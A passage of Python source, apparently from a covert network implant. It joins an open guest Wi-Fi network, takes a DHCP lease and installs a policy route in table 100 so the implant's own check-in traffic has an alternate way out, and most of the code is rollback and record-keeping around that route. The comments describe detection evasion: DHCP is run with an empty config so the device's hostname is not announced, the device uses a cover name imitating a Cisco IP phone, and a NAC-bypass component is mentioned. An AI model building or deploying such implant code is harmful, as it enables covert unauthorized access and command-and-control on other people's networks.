        # and the rollback's release could only ever end the last one.
        self._radio_release(iface)
        # **`-cf /dev/null`, so this device does not announce itself.**
        # Debian's `/etc/dhcp/dhclient.conf` carries
        # `send host-name = gethostname();`, so every DHCP exchange put
        # this implant's hostname in option 12 -- measured against a real
        # `dnsmasq` with its own `/etc/hosts` emptied: `client provides
        # name: SEP001BD5A1B2C3`, the cover name out of
        # `configs/raccoon.yaml`, in the server's log and in its lease
        # database. On a guest network that is an IP phone's name on a
        # wireless SSID, from a MAC that does not match the digits in
        # it; on the tapped network it is a second name for the host's
        # own MAC. An empty config file is the whole of the fix: the
        # lease still carries `fixed-address`, `option subnet-mask` and
        # `option routers`, measured, which is all either reader wants.
        failure = step(["dhclient", "-1", "-cf", "/dev/null",
                        "-sf", "/bin/true", "-lf", lease,
                        "-pf", _WAY_OUT_RADIO_PID, iface])
        self._radio_private()
        if failure:
            return self._radio_rollback(
                iface, None, "DHCP on %s failed: %s" % (iface, failure))
        address, prefix, router = _radio_lease(lease)
        if not address or not router:
            return self._radio_rollback(
                iface, None, "the DHCP lease named no address and gateway "
                             "this rung could use")

        # `replace` and not `add`, here and for the route below. A second
        # attempt is the ordinary case -- no verb tests its own result --
        # and `add` answers "File exists", which used to roll the working
        # association back on top of itself. **Not `addr flush` either**,
        # which was the first fix for that and was worse: it deletes every
        # address on the onboard radio, including an operator's management
        # address, and nothing can put that back.
        failure = step(["ip", "addr", "replace", "%s/%d" % (address, prefix),
                        "dev", iface])
        if failure:
            return self._radio_rollback(
                iface, None, "%s could not be given %s: %s"
                % (iface, address, failure))

        # **What that `replace` is about to displace**, read before it
        # runs and put back by the rollback. `ip route replace` overwrites
        # a route with the same key silently, and the key here --
        # `default dev <iface> table 100` -- can be an operator's own:
        # nothing reserves table 100, which is the ruling
        # `_RADIO_RULE_PREF` already makes about the *rules* in it.
        # `nac_bypass` keeps the same ledger for the main table's default
        # and for the same reason.
        installing = "default via %s dev %s" % (router, iface)
        # **Kept across a repeat**, which this file calls the ordinary
        # case two screens up: the second attempt finds only this rung's
        # own route, reads back nothing -- correctly -- and the nothing
        # then *overwrote* the operator's route from the first attempt.
        # Every later rollback restored nothing and said every step had
        # been undone. Measured.
        displaced, already = self._radio_table_route(installing)
        if displaced is None:
            # **The install refuses too.** Both replays and the audit
            # were given the `None`-is-not-an-answer ruling and the one
            # actor with a *destructive* command was not: the reading
            # was laundered into `""`, the `ip route replace` went out
            # blind, and an operator's route was destroyed with
            # `displaced: ""` on record. `ip route show table` is a
            # netlink dump and `replace` is one message, so a dump that
            # fails while the write succeeds is an ordering, not a
            # hypothesis.
            return self._radio_rollback(
                iface, address,
                "table %s could not be read, so a route this install "
                "would displace could not be recorded"
                % self._RADIO_TABLE)
        ledger = self._radio_ledger() or {}
        if displaced and displaced in (self._radio_route,
                                       ledger.get("installed")):
            # **A route this rung installed, not an operator's.**
            # `already` only catches one worded *identically* to the
            # route about to be installed, and a repeat whose lease
            # names a different gateway -- a second AP on the SSID, a
            # DHCP reconfiguration, another open SSID, all of which
            # this file calls ordinary -- displaces the earlier
            # attempt's own default.
            #
            # And the comparison is against the **disk** as well as this
            # process's memory, because the memory is empty in exactly
            # the window the file exists for: a process that is killed
            # leaves its own route in the table whenever something else
            # keeps the device's addresses alive, and the *next*
            # process's install then read that route as an operator's,
            # recorded it, and a later sweep replayed it -- installing
            # an open guest network's gateway as a default inside the
            # operator's own policy table, deleting the record, and
            # writing a clean line on the trail. Measured end to end on
            # a real kernel.
            displaced = ""
        # **And the disk's carry-forward reaches memory too.** The file
        # kept a displacement across a repeat and this line did not, so
        # in a *second* process -- the ordinary case, since the file
        # exists because the first one died -- `self._radio_displaced`
        # stayed empty: the rollback replayed nothing, removed nothing,
        # and returned "every step the rung could have taken has been
        # rolled back". Measured. That is the path with no next start to
        # heal it: `systemctl stop`, an operator pulling the box, and a
        # complete removal, which now deletes the record.
        failure = step(self._radio_replace(installing))
        if failure:
            # **And nothing is recorded, in memory either.** This line
            # used to sit above the command, which is the mistake the
            # comment below describes for the *durable* half and the
            # in-memory half was not moved with it: an open network
            # handing an off-subnet router makes this `replace` fail --
            # measured -- and the teardown then believed it had
            # displaced a route it had not touched, refused to "replay"
            # it because the table still held it, said the table held
            # "neither this rung's own route nor nothing" about that
            # very route, and told rung 4 the radio rung could not be
            # rolled back. After a rollback that changed nothing.
            return self._radio_rollback(
                iface, address,
                "the scoped route could not be installed: %s" % failure)
        self._radio_displaced = (displaced or self._radio_displaced
                                 or ledger.get("displaced") or "")
        # **And on the disk, after the command it records.** The record
        # lived only in memory, so a SIGKILL left an operator's own
        # table-100 default permanently replaced by the guest gateway --
        # measured, with their own rule still selecting it and nothing
        # anywhere saying a route had been displaced. It was then
        # written *before* the `replace`, which an open network can make
        # fail by handing an off-subnet router: the file outlived a
        # displacement that never happened, and the next sweep replayed
        # that spec over whatever the operator had in the table by then.
        #
        # Both facts, because one without the other cannot be read:
        # `installed` is what this rung put there, which is how a later
        # process tells its own route from an operator's, and
        # `displaced` is what it took out. A displacement already on
        # record is **kept** when this attempt displaces nothing of
        # anybody's -- the same ruling the in-memory ledger carries
        # across a repeat.
        # **Whose route is in that table, decided before it is written
        # down.** `already` is the table holding exactly this route
        # before the install, which has two causes: a repeat of this
        # rung -- the ordinary case, where the route is the previous
        # attempt's and is this rung's to take back -- or an operator
        # who happens to hold the same words. `_radio_route` and the
        # record tell the two apart; where neither claims it, the route
        # is left alone on the teardown, because leaving one of this
        # rung's is the smaller harm.
        #
        # This decision sat *below* the record, which recorded
        # `installed: installing` unconditionally -- so a record claimed
        # a route the very same call had just decided was somebody
        # else's, and both readers of `installed` take it as proof of
        # ownership. Measured on a real kernel: the teardown then
        # answered "table 100 still holds `<the operator's route>`, the
        # route this rung installed, so it is **not** clean" with
        # `rolled` false, which is what rung 4 reads to write "an
        # address, an association and a DHCP client may be left on the
        # radio" at the moment of the one irreversible move -- with no
        # rule, no address and no client on the device. And the startup
        # sweep repeated the accusation at every start for ever, because
        # its retirement needs `route != installed` and that could never
        # become true.
        mine_already = installing in (self._radio_route,
                                      ledger.get("installed"))
        self._radio_route = ("" if already and not mine_already
                             else installing)
        keeping = displaced or ledger.get("displaced") or ""
        # What this rung has put in that table, ever: this attempt's
        # route when it is this rung's, and otherwise whatever an
        # earlier attempt recorded. Both empty means the record has
        # nothing left to say and goes.
        mine = self._radio_route or ledger.get("installed") or ""
        if not mine and not keeping:
            self._way_out_remove(_WAY_OUT_RADIO_ROUTE_NAME)
            record = None
        else:
            record = {"version": _WAY_OUT_RADIO_ROUTE_VERSION,
                      "installed": mine,
                      "displaced": keeping}
        if record is not None and keeping and keeping == ledger.get(
                "displaced"):
            # **The failed-replay count rides with the displacement it
            # counts.** It was dropped by every later install, so three
            # starts that could not put a route back got a fresh budget
            # from the next successful rung-3 attempt -- an unbounded
            # bound, on a device that keeps climbing the rung. It goes
            # when the displacement it belongs to goes.
            tries = ledger.get("tries")
            if isinstance(tries, int) and not isinstance(tries, bool):
                record["tries"] = tries
        if record is not None:
            self._way_out_write(_WAY_OUT_RADIO_ROUTE_NAME, record)
        # What to delete on the way out, which is **this** route and not
        # "whatever default is on that device": the rollback used to run
        # `ip route del default dev <iface> table 100`, which takes an
        # operator's own default on the radio -- at a metric this rung
        # never uses, on attempts that installed nothing at all, with no
        # record of it anywhere. The kernel refuses a `del` whose
        # gateway does not match, measured, so the exact form is both
        # safe and idempotent.
        # **And only when this rung put it there.** `already` is the
        # table holding exactly this route before the install, which has
        # two causes: a repeat of this rung -- the ordinary case, where
        # the route is the previous attempt's and is this rung's to take
        # back -- or an operator who happens to hold the same words, who
        # had it deleted by name on the way out by a rollback whose
        # sentence says it undid only its own steps. `_radio_route` is
        # what tells the two apart, and after a crash of this process it
        # is empty: the route is then left rather than taken, because
        # leaving one of this rung's is the smaller harm. The startup
        # sweep does not delete it either -- it puts back what the
        # *install* recorded, from the file beside the lease, and names
        # anything else it finds in that table.
        # `_radio_route` is set where that decision is made, above the
        # record it governs: **the disk as well as this process's
        # memory**, because the install's *displacement* attribution was
        # given the record to read and this one was not -- a fresh
        # process whose repeat finds its predecessor's route already
        # there disowned it, so its own teardown never deleted that
        # route and the record was never retired.
        #
        # `ip rule` has no `replace` and stacks silently, so the rule is
        # removed before it is added. A delete of a rule that is not there
        # is a non-zero exit and nothing else.
        #
        # **With this rung's own priority**, which is how the rollback
        # tells its rules from an operator's: see `_RADIO_RULE_PREF`.
        step(self._radio_rule("del", address))
        failure = step(self._radio_rule("add", address))
        if failure:
            return self._radio_rollback(
                iface, address,
                "the source rule could not be installed: %s" % failure)
        # And the thing that makes the rule mean something: every socket
        # this implant opens from now on leaves by that address, so the
        # rule matches and the table-100 route is the one taken. Without
        # this the rung installed a route nothing could ever select.
        self._way_out_bind(address)
        # The lease stays, in the 0700 directory with the rest of the
        # handoff, and it is not litter: it carries the **prefix**, and a
        # rollback has to delete an address the kernel may have no rule
        # for -- `ip addr replace` succeeded and `ip rule add` did not --
        # where `ip addr del <address>/24` against a /22 lease leaves the
        # address on the interface. *Which* addresses this rung installed
        # is asked of the kernel instead: see `_radio_installed`.
        return ("Radio associated: %s on %s as %s, with its default route in "
                "table %s and a source rule for %s -- this implant's own "
                "traffic only, and never the host's. Not a test of the way "
                "out: the next check-in is"
                % (ssid, iface, address, self._RADIO_TABLE, address))

    def _radio_rollback(self, iface: str, address: Optional[str],
                        problem: str) -> str:
        """`_radio_rollback_report`'s sentence, for a caller that wants only it.

        Six of the radio verb's seven failure paths `return` this
        directly. Rung 4 and nothing else needs the second half of the
        answer -- whether there *was* anything to roll back -- because it
        has a sentence of its own to write about it.
        """
        answer, _rolled = self._radio_rollback_report(iface, address, problem)
        return answer

    def _radio_rollback_report(self, iface: str, address: Optional[str],
                               problem: str) -> Tuple[str, bool]:
        """Undo the whole rung, not only this attempt's steps, and say why.

        Part of the rung and not a follow-up: a half-configured radio is
        an interface with an address and no route, which is a change the
        operator cannot see and cannot undo from the far side.

        **Everything the rung could have installed, whether or not this
        attempt installed it.** It used to undo only its own steps, so a
        failure early in a second attempt left the first attempt's source
        rule and its table-100 route behind. The commands are idempotent:
        deleting a rule that is not there is a non-zero exit and nothing
        else, and `_radio_run` reports rather than raises.

        **Including the one whose effect is a process.** `-1` bounds the
        first acquisition and does not stop `dhclient` daemonising once
        it has a lease, and nothing here ended it -- so every attempt
        left a client renewing on the guest SSID for the life of the
        device, from an unknown MAC, with its own hostname in option 12,
        after a rollback whose own sentence says every step was undone.
        The release goes first, while the interface still has the
        address it is releasing.

        The answer is `(sentence, rolled)`, and `rolled` is False when
        there was nothing to roll back: rung 4 appended a sentence
        saying the radio rung had been rolled back **first**, on the
        strength of having called this, and that sentence went into the
        trail on the one attempt where the refusal below had rolled
        nothing back at all.
        """
        if not iface:
            # **Refused here rather than at the caller**, which is the
            # ruling this method already made about the prefix: rung 4
            # called it as `_radio_rollback(iface or "", ...)` while
            # `Beacon.stop()` guarded the identical call with `if
            # iface:`, so with the radio gone from sysfs three commands
            # went out with no device at all and the release returned
            # early -- no `dhclient -r`, and an answer that said every
            # step had been rolled back. The bind is still dropped,
            # because that is this process's own and does not need a
            # device.
            self._way_out_bind("")
            logger.warning(
                "way out: the radio rung cannot be rolled back because "
                "this host has no wireless interface any more (%s). The "
                "source bind is dropped; an association, an address and a "
                "DHCP client may be left on it", problem)
            return ("[error] Not using this implant's own radio: %s. There "
                    "is no wireless interface left to roll back, so the "
                    "source bind was dropped and nothing else could be."
                    % problem, False)
        self._radio_release(iface)
        # **The prefix out of the lease, not a parameter.** It was one,
        # defaulting to 24, and a caller added later forgot it -- so the
        # rollback ran `ip addr del <address>/24` against a /22 lease,
        # which the kernel answers "Address not found" to, leaving the
        # address on the interface after the sentence that says every
        # step was rolled back. The lease is the file this rung keeps for
        # exactly this question, and reading it here means no caller can
        # get it wrong.
        leased, prefix, _router = _radio_lease(
            self._way_out_path(_WAY_OUT_RADIO_LEASE_NAME))
        # **This rung's own route, not the table.** It was `ip route
        # flush table 100`, which deletes every route an operator has in
        # that table -- on devices this rung has never named -- and
        # nothing here could put one back. Nothing reserves table 100;
        # it is the number every Linux policy-routing document uses for
        # its example, which is the ruling `_RADIO_RULE_PREF` already
        # makes about the rules in it and which the route half never
        # got. Measured: three operator routes in table 100, one of them
        # on another interface, all gone after one rollback whose
        # sentence says every step the rung could have taken was undone,
        # and whose read-back looks only at addresses and rules.
        #
        # **The route this process installed, exactly**, and nothing when
        # it installed none: `ip route del default dev <iface> table 100`
        # took an operator's own default on the radio, including on the
        # attempts that failed before the install -- an association that
        # was refused, a DHCP server that did not answer -- where this
        # rung had put nothing there to take. The kernel refuses a `del`
        # whose gateway does not match, measured, so naming the route is
        # what makes the command safe.
        # What this rung put in that table, from memory or from the
        # record. The fallback is reached in *this* process, through the
        # `already`/carry-forward path -- a repeat that finds its own
        # route already there and takes the displacement forward from
        # the file. It is **not** reached in a fresh process, where both
        # readers of it are empty by construction; an earlier comment
        # here claimed that case and was wrong about it.
        #
        # `installed_route` and **not** `installed`: this method binds
        # that second name 80 lines down to `_radio_installed(iface)`,
        # which answers a *list of addresses*. The replay's precondition
        # read the rebound name, so it compared a route spec against a
        # list -- always unequal, so the guard never allowed the replay
        # it was built to allow, and both its warning and its answer
        # said the table held "neither this rung's own route nor
        # nothing" about a route that was verbatim its own record's
        # `installed`. Measured on a real kernel, and the mutation that
        # deletes the comparison entirely survived the suite.
        installed_route = (self._radio_route
                           or (self._radio_ledger() or {}).get("installed")
                           or "")
        if self._radio_route:
            self._radio_run(["ip", "route", "del"]
                            + self._radio_route.split()
                            + ["table", self._RADIO_TABLE])
            self._radio_route = ""
            if not self._radio_displaced:
                # **And the record goes with it when there is nothing to
                # put back.** Its removal was gated on a displacement,
                # and the ordinary deployment displaces nothing -- an
                # empty table 100 -- so the file became immortal:
                # `installed` alone is a truthy record, and the sweep's
                # "no mark was left, and a route it displaced was still
                # recorded" branch then wrote `rolled: true` on the
                # trail at **every start, for ever**, about a route
                # nobody displaced. Measured over three restarts. That
                # is the harm `_WAY_OUT_RADIO_ROUTE_TRIES` exists to
                # stop, one branch over, as a positive claim rather
                # than a complaint.
                #
                # Here rather than beside the replay below, because
                # *this* is the rollback taking its own route out --
                # which is what the record is for. Below is where the
                # sweep is still about to read it.
                #
                # **And only when the kernel agrees it is gone.** The
                # `del`'s exit status was discarded, and a refused `del`
                # is not exotic: the kernel answers exit 2, `No such
                # process`, for a route whose gateway has moved on, and
                # `ip` missing from a unit's PATH is the failure this
                # file has a whole test class about. The record was then
                # deleted with this rung's own `default via <a guest
                # AP's gateway>` still in the operator's policy table --
                # and the *next* process's install read that route as an
                # operator's, which is verbatim the harm the record
                # exists to prevent. Measured on a real kernel.
                holds, _already = self._radio_table_route("")
                if holds is not None and holds != installed_route:
                    self._way_out_remove(_WAY_OUT_RADIO_ROUTE_NAME)
        # The address comes off in the **same** loop as the rule, and for
        # the same reason the loop exists: an attempt that failed before
        # it had an address of its own -- the DHCP arm is the ordinary
        # case, a guest network that stops answering -- was called with
        # `address=None`, so the `ip addr del` was skipped and the
        # *previous* attempt's address stayed configured on the radio
        # after the sentence that says every step was rolled back. Its
        # lease had just been released, so the server believes that
        # address is free and will hand it to another client: a duplicate
        # address on an open network, from a device impersonating an IP
        # phone, with no rule and no route so nothing of this implant's
        # can even use it.
        # **Every address this rung has on the interface**, by the
        # kernel's own record of it -- the source rules into this rung's
        # own table -- each at the prefix the kernel says it has. `ip
        # addr replace B` does not remove `A` and `ip rule add from B`
        # does not remove `from A`, so a repeat that landed elsewhere
        # left the first address configured with its lease already
        # released: a duplicate address on an open network from a device
        # impersonating an IP phone.
        #
        # **And the address the lease names**, which is the set the rule
        # reader cannot see: an `ip rule del` that succeeds with an `ip
        # addr del` that does not -- the kernel refusing it, or the
        # prefix read failing so `bits` is None -- leaves an address with
        # no rule into this table, and the *next* rollback then reports
        # the interface clean. The lease is the file this rung keeps for
        # exactly that question -- for the prefix, which the page says,
        # and for the address, which it now says too --
        # and `dhclient -r` keeps its `fixed-address` and its mask in the
        # release block it appends -- measured. So it is read back here
        # as well as for the prefix.
        # `None` from either reader is **not** "none": it is "the
        # kernel could not be asked", and the two readers carry that
        # distinction in their docstrings. Laundered into `[]` and `{}`,
        # the prefix fell back to the lease's guess and the wrong-prefix
        # `ip addr del` this method exists to avoid went out anyway. The
        # read-back below says so, which is why this is a warning and
        # not a refusal: the undo is still worth running.
        installed = self._radio_installed(iface)
        shown_now = self._radio_addresses(iface)
        if installed is None or shown_now is None:
            logger.warning(
                "way out: the radio rung is rolling back on %s without the "
                "kernel's answer about %s, so an address it installed may "
                "come off at the lease's length rather than its own (%s)",
                iface,
                "its own rules" if installed is None else "its addresses",
                problem)
        candidates = installed or []
        known = [found for found, _bits in candidates]
        # **The kernel's own length first, the lease's only as a
        # fallback.** `_radio_lease` answers 24 for a lease it could not
        # read or one with no `option subnet-mask`, and the state these
        # two candidates exist for is exactly the one where the rule
        # reader cannot supply a prefix -- so the guess was what got
        # used, and `ip addr del <x>/24` against a /22 is refused by the
        # kernel, measured, leaving the address on the radio with its
        # lease already released. Twenty lines below, this method
        # refuses to guess at all.
        for extra in (address, leased):
            if extra and extra not in known:
                candidates.append((extra,
                                   (shown_now or {}).get(extra, prefix)))
                known.append(extra)
        for candidate, bits in candidates:
            if not candidate:
                continue
            self._radio_run(self._radio_rule("del", candidate))
            # **And the address only at a prefix the kernel gave.**
            # `bits` is None for an address that has a rule and is not
            # on the interface -- the kernel answered the rule read and
            # not the address read, or the address is already gone -- and
            # the first form of this filled that in with /24, which is
            # the wrong-prefix delete this method exists to avoid: `ip
            # addr del <x>/24` against a /22 answers "Address not found"
            # and leaves it configured. There is nothing to delete at a
            # prefix nobody reported.
            if bits is None:
                continue
            # **And the kernel's secondaries, kept.** Deleting a
            # *primary* address removes every secondary in its subnet on
            # that device -- measured, `promote_secondaries` is 0 by
            # default -- so an operator with their own address on the
            # radio's network lost it to this `del`, after a sentence
            # saying this rung deletes exactly what it added. With the
            # flag at 1 the secondary is promoted instead; measured
            # both ways. Written through `/proc` and put back, which is
            # the shape `nac_bypass` arrived at for `keep_addr_on_down`:
            # `sysctl -w` cannot address a dotted device name, and a
            # radio can be `wlan0.5`.
            promote = self._radio_promote(iface, "1")
            self._radio_run(["ip", "addr", "del",
                             "%s/%d" % (candidate, bits),
                             "dev", iface])
            if promote is not None:
                self._radio_promote(iface, promote)
        self._radio_run(["iw", "dev", iface, "disconnect"])
        # **Down only if this rung raised it.** An interface that was
        # already up is one the rung found, and downing it undoes a step
        # nobody took: it can be carrying an operator's own management
        # address, and a down radio answers `iw scan` with nothing -- so
        # the scout publishes no SSID, the gate declines `radio` before
        # the verb that raises it can run, and the rung is gone for the
        # rest of the deployment.
        #
        # **And the flag is set from the kernel, not from having run the
        # command.** It was cleared unconditionally, so a refused `ip
        # link set <iface> down` left the radio up with this process
        # believing it had not raised it -- and the next attempt
        # recomputes the flag from an interface that is now up, so
        # nothing ever downs it again. An onboard radio left up for the
        # rest of the deployment, on the 13 W budget this rung refuses a
        # USB adapter over.
        downed = self._radio_raised
        if downed:
            self._radio_run(["ip", "link", "set", iface, "down"])
            self._radio_raised = self._radio_is_up(iface)
        self._way_out_bind("")
        # **And the route the install displaced, after all of that.**
        # `ip link set <iface> down` deletes every route through the
        # interface, so a replay before it was a route restored three
        # commands too early -- measured, and the same ordering
        # `nac_bypass.stop()` was corrected for in round 23. The exit
        # status is read, because a route this rung cannot put back must
        # not be one it claims to have kept.
        refused = ""
        displaced = self._radio_displaced
        if displaced:
            # **Over this rung's own route, or an empty table, and
            # nothing else** -- the precondition the sweep's replay was
            # given and this one was not: the same act, two callers, one
            # fix. Measured on a real kernel: an operator's *newer*
            # default, put in table 100 while the rung was up,
            # overwritten on teardown by the route from before it, the
            # record deleted, and "every step the rung could have taken
            # has been rolled back" on the trail. The page states the
            # guarded behaviour without qualification.
            # **The same guard the sweep's replay has.** This one had
            # none of it -- no shape check, no `nhid` ruling, no device
            # check -- and `displaced` is filled from the record
            # whenever the attempt displaced nothing of its own, so the
            # durable input the sweep will not hand to the kernel
            # unvalidated was handed over here directly. One reader for
            # the question, which is the rationale `_radio_replace` and
            # `_radio_rule` already carry.
            runnable, why_not = self._radio_replayable(displaced)
            holds, _already = self._radio_table_route("")
            if why_not:
                logger.warning("way out: %s (%r), so it is not put back",
                               why_not, displaced)
                self._radio_displaced = ""
                # The same reading its sibling in the sweep takes: a
                # sentence about the record is a claim about the disk.
                if self._radio_ledger_forget_displacement(
                        self._radio_ledger()
                        or {"installed": installed_route,
                            "displaced": displaced}):
                    refused = "%s, so it is not put back" % why_not
                else:
                    refused = ("%s, so it is not put back -- and the "
                               "displacement could not be dropped from the "
                               "record, which this process cannot write, so "
                               "the next start will try again" % why_not)
            elif holds is None or (holds and holds != installed_route):
                logger.warning(
                    "way out: this rung displaced `%s` in table %s and that "
                    "table now %s -- so nothing is replayed and the record "
                    "is kept: putting it back would take whatever is there "
                    "now out", displaced, self._RADIO_TABLE,
                    "could not be read" if holds is None
                    else "holds `%s`, which is neither this rung's own route "
                         "nor nothing" % holds)
                # **Not a `return`.** This method's closing argument is
                # that the exit status is the wrong question and the
                # right one is what the kernel has afterwards -- and an
                # early return here skipped exactly that read-back, so
                # the sentence said "the rollback ran every step it
                # could" with the leased address still configured and
                # its lease released: a duplicate address on an open
                # network, which three screens of comments here are
                # about. The refusal is carried to the end instead.
                refused = ("the route this rung displaced in table %s is "
                           "**not** put back, because that table %s, so "
                           "the record is kept for the next start"
                           % (self._RADIO_TABLE,
                              "could not be read" if holds is None
                              else "now holds something this rung did not "
                                   "put there"))
                self._radio_displaced = ""
            else:
                refused = ""
                code, output = self._radio_run(
                    self._radio_replace(runnable))
                self._radio_displaced = ""
                if code == 0:
                    self._way_out_remove(_WAY_OUT_RADIO_ROUTE_NAME)
                else:
                    # **Kept when the replay failed**, which is the
                    # opposite of what this did once: the one durable
                    # record of an operator's displaced route was
                    # deleted by the attempt that could not put it back,
                    # so nothing could try again.
                    #
                    # **And said in the answer.** The exit status was
                    # read and then not used in the claim: the sentence
                    # still said "every step the rung could have taken
                    # has been rolled back" with `rolled` true, so rung
                    # 4 reported the radio rung had gone first and the
                    # trail said the teardown finished -- while the
                    # operator's route was missing from table 100 and
                    # only a warning log said so. The precondition arm
                    # one branch up had this right.
                    refused = ("the route this rung displaced in table %s "
                               "could not be put back (%s), so the record "
                               "is kept for the next start"
                               % (self._RADIO_TABLE, output.strip()))
                    logger.warning(
                        "way out: the radio rung could not put back the "
                        "route it displaced in table %s (%r): %s. The "
                        "record is kept, so the next start of this process "
                        "tries again",
                        self._RADIO_TABLE, displaced, output.strip())
        # **What the kernel holds now, not what was attempted.** Six
        # commands go out above and this method reported "every step the
        # rung could have taken has been rolled back" without reading one
        # exit status -- in the sentence that *is* the trail's `outcome`,
        # and with the `True` that makes rung 4 say the radio rung went
        # first. Its own comments agonise over exactly the case that
        # breaks it: an `ip addr del` the kernel refuses leaves the leased
        # address configured with its lease already released, which is a
        # duplicate address on an open network from a device impersonating
        # an IP phone.
        #
        # The exit status is the wrong question -- a delete of something
        # that is not there is a non-zero exit and nothing else, which is
        # why these commands are called idempotent two screens up. The
        # right question is what the kernel has afterwards, and it is
        # asked about **both** halves: the addresses this undo tried to
        # remove, because a successful `ip rule del` with a refused `ip
        # addr del` hides the address from the rule reader; and the rules,
        # because the other order leaves one selecting a flushed table.
        # The `bits is None` skip above lands here too.
        #
        # `nac_bypass.stop()`'s route replay was given this treatment one
        # round earlier, and this was its sibling: the same promise, the
        # same mechanism, the other file.
        # **What this rung's own table holds, read once, for all four
        # ways out of here.** Only the last of them said anything about
        # it, and `held` was not even read on the other three: they
        # return `False`, so nothing was false -- but `_radio_also`'s
        # own docstring argues that a sentence naming one thing left
        # behind and not the other is a sentence an operator reads as
        # complete, and these three are the paths where the kernel could
        # not be asked something, which is when both facts matter most.
        held, _already = self._radio_table_route("")
        left_mine = bool(installed_route) and held == installed_route
        # Cleared before the three refusal returns below, so a reader
        # cannot see a previous report's answer. Also a conservative
        # line this suite cannot reach: the sweep calls this once per
        # process, and the teardown's caller does not read the flag --
        # it is here so that a second reader added later cannot be
        # handed a stale True.
        self._radio_only_the_table = False
        if held is None:
            about_the_table = (" Table %s could not be read afterwards, so "
                               "this answer cannot say what is left in it."
                               % self._RADIO_TABLE)
        elif left_mine:
            about_the_table = (" But table %s still holds `%s`, the route "
                               "this rung installed, so it is **not** clean."
                               % (self._RADIO_TABLE, held))
        else:
            about_the_table = ""
        shown = self._radio_addresses(iface)
        if shown is None:
            logger.warning(
                "way out: the radio rung ran every step of its rollback and "
                "then could not ask the kernel what is left on %s, so it "
                "cannot say the interface is clean (%s)", iface, problem)
            return ("[error] Not using this implant's own radio: %s. Every "
                    "step the rung could have taken was run, and the kernel "
                    "could not then be asked what is left on %s -- so this "
                    "answer cannot say that it is clean.%s%s"
                    % (problem, iface, about_the_table,
                       self._radio_also(refused)), False)
        left = [candidate for candidate, _bits in candidates
                if candidate and candidate in shown]
        rules = self._radio_installed(iface)
        if rules is None:
            logger.warning(
                "way out: the radio rung ran every step of its rollback and "
                "then could not ask the kernel which of its source rules are "
                "left on %s, so it cannot say the interface is clean (%s)",
                iface, problem)
            return ("[error] Not using this implant's own radio: %s. Every "
                    "step the rung could have taken was run, and the kernel "
                    "could not then be asked which of this rung's own rules "
                    "are left on %s -- so this answer cannot say that it is "
                    "clean.%s%s" % (problem, iface, about_the_table,
                                    self._radio_also(refused)), False)
        for rule in [found for found, _bits in rules]:
            if rule not in left:
                left.append(rule)
        if left:
            logger.warning(
                "way out: the radio rung's rollback ran every step and the "
                "kernel still reports %s on %s. An address left there is "
                "configured with its lease already released, so the server "
                "may hand it to another client: a duplicate address on an "
                "open network, from this device. Nothing here could take it "
                "off (%s)", ", ".join(left), iface, problem)
            return ("[error] Not using this implant's own radio: %s. The "
                    "rollback ran every step it could and the kernel still "
                    "reports %s on %s afterwards -- with the lease released, "
                    "so that address is neither this implant's nor free. The "
                    "warning log repeats it.%s%s"
                    % (problem, ", ".join(left), iface, about_the_table,
                       self._radio_also(refused)), False)
        # **The interface's state read, and the reason told apart from
        # it.** The clause used to read ", as this rung found it", which
        # is a claim about the world taken from a fact about this
        # process: in the startup sweep `_radio_raised` is always False,
        # because the process that raised the radio is dead -- so the
        # sentence said the rung found an interface up that its own
        # earlier run had brought up from down. "This process did not
        # change it" is the fact there is evidence for. This said "is down" whenever the rung had *run* the down
        # command, so a refused `ip link set down` was reported as a
        # down interface -- and the two halves are two facts: what the
        # kernel says now, and whether this rung touched it at all. An
        # interface this rung raised and could not put back down is a
        # step that did not come off, so it is not a clean rollback.
        up = self._radio_is_up(iface)
        if up and downed:
            logger.warning(
                "way out: the radio rung's rollback took everything off %s "
                "and could not put the interface back down, so a radio this "
                "rung raised is left up (%s)", iface, problem)
        # **This rung's own route, asked of the kernel like the rest.**
        # This sentence read back the addresses and the rules and then
        # said "every step has been rolled back" without looking in the
        # table it writes to -- so a `del` the kernel refused, or one
        # that never ran because `ip` was off a unit's PATH, left
        # `default via <a guest AP's gateway>` in the operator's policy
        # table under a clean answer with `rolled` true: rung 4 was told
        # the radio rung had gone first, and the trail said the teardown
        # finished. The startup sweep was given this ruling -- its
        # verdict comes from its own audit -- and the teardown, which is
        # the path that runs on every restart, was not. Three screens of
        # this method argue that the exit status is the wrong question
        # and the kernel's answer is the right one; this was the last
        # command still taken on trust. Read above, with the three
        # earlier returns that now carry it too.
        if left_mine:
            logger.warning(
                "way out: the radio rung's rollback ran every step and table "
                "%s still holds `%s`, which is the route this rung "
                "installed. Nothing here could take it off (%s)",
                self._RADIO_TABLE, held, problem)
        elif held is None:
            # **And a table nobody could read is not a clean one.** The
            # ruling this whole method is built on, applied to its last
            # reader: the sweep's verdict was given it a round earlier
            # and this one answered `rolled: true` over a reading it
            # never took.
            logger.warning(
                "way out: the radio rung's rollback ran every step and table "
                "%s could not then be read, so it cannot say what is left "
                "in it (%s)", self._RADIO_TABLE, problem)
        # **The lead clause follows the verdict.** This always opened
        # "Every step the rung could have taken has been rolled back",
        # and then appended the table clause and the refusal -- so a
        # teardown that left this rung's own route in the operator's
        # policy table produced "Every step ... has been rolled back ...
        # But table 100 still holds `<this rung's route>`, so it is
        # **not** clean", which contradicts itself in its first ten
        # words. Rung 4 quotes this sentence verbatim on the trail at
        # the moment of the one irreversible move, so its opening is
        # what whoever recovers the device reads first.
        clean = (not (up and downed) and not refused and not left_mine
                 and held is not None)
        # **And whether the table was the *only* thing holding it
        # back.** The startup sweep replays the displaced route after
        # this report, which takes back exactly the route `left_mine`
        # is about -- and with nothing else unclean, the box then is
        # clean while this report's `rolled: false` says otherwise.
        # Measured: one append-only trail line carried
        # `rolled: false` and "it is **not** clean" beside
        # `route_left: ''`, about a box whose table, rules and
        # addresses were all the operator's.
        #
        # Recorded on the instance rather than returned, because three
        # of this method's four returns are refusals where the question
        # does not arise, and a fourth tuple element on all of them
        # would be four callers changed to carry a value three of them
        # must ignore. `_radio_sweep_finish` is the one reader.
        # `not refused` and `held is not None` are **conservative terms
        # this suite cannot reach**, recorded rather than left looking
        # tested: `refused` is only set when this report had a
        # displacement of its own to replay, which on the fresh-process
        # path comes from the ledger -- and then `_radio_replay_ledger`
        # has nothing left to replay, so `replayed` is empty and the
        # promotion below never runs. `held is None` is already excluded
        # by `left_mine`, which compares `held` to a route. Both stay
        # because the flag's whole job is to be narrower than `rolled`,
        # and a term that cannot fire costs nothing.
        self._radio_only_the_table = bool(
            left_mine and not (up and downed) and not refused
            and held is not None)
